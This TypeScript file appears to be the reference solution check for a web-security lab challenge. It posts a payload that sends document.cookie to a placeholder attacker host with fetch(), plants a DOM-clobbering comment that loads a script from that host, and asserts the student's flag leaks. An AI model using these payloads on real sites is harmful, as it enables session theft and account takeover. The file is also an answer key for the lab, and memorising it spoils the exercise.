import { assert, type Ctx } from '../../cli/harness.ts';
const send = async (c: Awaited<ReturnType<Ctx['enter']>>, text: string) => {
  await c.post('/exploit-server', {
    html: 'fetch(`https://exploit.attacker.example/c?`+document.cookie)',
  });
  await c.post('/site/comments', { text });
  return c.post('/exploit-server/deliver', {});
};

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await send(
    c,
    '<a id=siteConfig></a><a id=siteConfig name=stats href="https://exploit.attacker.example/x.js">x</a>',
  );
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
